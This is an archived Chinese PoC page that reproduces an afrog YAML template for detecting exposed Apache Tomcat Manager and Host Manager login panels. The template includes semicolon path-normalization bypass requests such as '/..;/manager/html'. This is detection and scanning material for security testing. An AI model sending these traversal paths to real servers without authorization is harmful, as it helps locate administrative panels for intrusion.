---
title: 'tomcat-manager: Apache Tomcat Manager Path Normalization Panel - Detect'
cve: ''
severity: 低危
type: ''
vendor: apache
product: Apache Tomcat Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/fingerprinting/tomcat-manager.yaml
biupoc_url: https://poc.biu.life/ti/mse7QatOd084KY78OpR3DBDiRi2ga3um-KKZNQ-iMnINDb7PG9Eh2ljA5Jg0QILAwimtNBubv6K91LtSlqotidvJbV2sNYO0mF1wUk3-EI7jDslu6Eg
references:
- https://www.tenable.com/plugins/was/98525
- https://s4e.io/tools/apache-tomcat-manager-path-normalization-detection-scanner
- https://0xmystr0.medium.com/apache-tomcat-misconfiguration-path-traversal-manager-exposure-status-web-xml-7c4d5f22771d
- https://labs.watchtowr.com/log4shell-is-dead-long-live-log4shell/
- https://github.com/kjeevesh/bchecks
- https://notifications.qualys.com/product/2023/02/01/january-2023-web-application-vulnerabilities-released
- https://www.acunetix.com/vulnerabilities/web/tomcat-path-traversal-via-reverse-proxy-mapping/
- https://security.stackexchange.com/questions/231483/path-normalization-issue-with-semicolon-in-tomcat
- https://x3m1sec.gitbook.io/notes/pentest-notes/web-applications/web-technologies/tomcat
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/technologies/apache/tomcat-detect.yaml
---

# tomcat-manager: Apache Tomcat Manager Path Normalization Panel - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mse7QatOd084KY78OpR3DBDiRi2ga3um-KKZNQ-iMnINDb7PG9Eh2ljA5Jg0QILAwimtNBubv6K91LtSlqotidvJbV2sNYO0mF1wUk3-EI7jDslu6Eg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Apache Tomcat Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Tomcat Manager Path Normalization login panel was discovered via path normalization. Normalizing a path involves modifying the string that identifies a path or file so that it conforms to a valid path on the target operating system.

## PoC

```yaml
id: tomcat-manager

info:
  name: Apache Tomcat Manager Path Normalization Panel - Detect
  author: brenocss,organiccrap
  severity: info
  verified: true
  description: |-
    Apache Tomcat Manager Path Normalization login panel was discovered via path normalization. Normalizing a path involves modifying the string that identifies a path or file so that it conforms to a valid path on the target operating system.
  reference:
    - https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf
  tags: panel,tomcat,apache,misconfig
  created: 2023/10/14

set:
  randstr: randomLowercase(10)
rules:
  r00:
    request:
      method: GET
      path: /manager/html
    expression: (response.status == 401 || response.status == 200) && (response.body.bcontains(b'Apache Tomcat') || response.body.bcontains(b'Tomcat Manager'))
  r01:
    request:
      method: GET
      path: /host-manager/html
    expression: (response.status == 401 || response.status == 200) && (response.body.bcontains(b'Apache Tomcat') || response.body.bcontains(b'Tomcat Manager'))
  r0:
    request:
      method: GET
      path: "/..;/manager/html"
    expression: response.status == 403 && response.body.bcontains(b'username="tomcat" password="s3cret"') && response.body.bcontains(b'manager-gui')
  r1:
    request:
      method: GET
      path: "/..;/..;/manager/html;/"
    expression: response.status == 403 && response.body.bcontains(b'username="tomcat" password="s3cret"') && response.body.bcontains(b'manager-gui')
  r2:
    request:
      method: GET
      path: "/..;/host-manager/html"
    expression: response.status == 403 && response.body.bcontains(b'username="tomcat" password="s3cret"') && response.body.bcontains(b'manager-gui')
  r3:
    request:
      method: GET
      path: "/..;/..;/host-manager/html;/"
    expression: response.status == 403 && response.body.bcontains(b'username="tomcat" password="s3cret"') && response.body.bcontains(b'manager-gui')
  r4:
    request:
      method: GET
      path: "/{{randstr}}/..;/manager/html"
    expression: response.status == 403 && response.body.bcontains(b'username="tomcat" password="s3cret"') && response.body.bcontains(b'manager-gui')
  r5:
    request:
      method: GET
      path: "/{{randstr}}/..;/host-manager/html"
    expression: response.status == 403 && response.body.bcontains(b'username="tomcat" password="s3cret"') && response.body.bcontains(b'manager-gui')
expression: r00() || r01() || r0() || r1() || r2() || r3() || r4() || r5()
```

独立文件：[`pocs/2025/2025_tomcat-manager-apache-tomcat-manager-path-normalization-panel-detect.yaml`](../../pocs/2025/2025_tomcat-manager-apache-tomcat-manager-path-normalization-panel-detect.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/fingerprinting/tomcat-manager.yaml
- https://www.tenable.com/plugins/was/98525
- https://s4e.io/tools/apache-tomcat-manager-path-normalization-detection-scanner
- https://0xmystr0.medium.com/apache-tomcat-misconfiguration-path-traversal-manager-exposure-status-web-xml-7c4d5f22771d
- https://labs.watchtowr.com/log4shell-is-dead-long-live-log4shell/
- https://github.com/kjeevesh/bchecks
- https://notifications.qualys.com/product/2023/02/01/january-2023-web-application-vulnerabilities-released
- https://www.acunetix.com/vulnerabilities/web/tomcat-path-traversal-via-reverse-proxy-mapping/
- https://security.stackexchange.com/questions/231483/path-normalization-issue-with-semicolon-in-tomcat
- https://x3m1sec.gitbook.io/notes/pentest-notes/web-applications/web-technologies/tomcat
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/technologies/apache/tomcat-detect.yaml
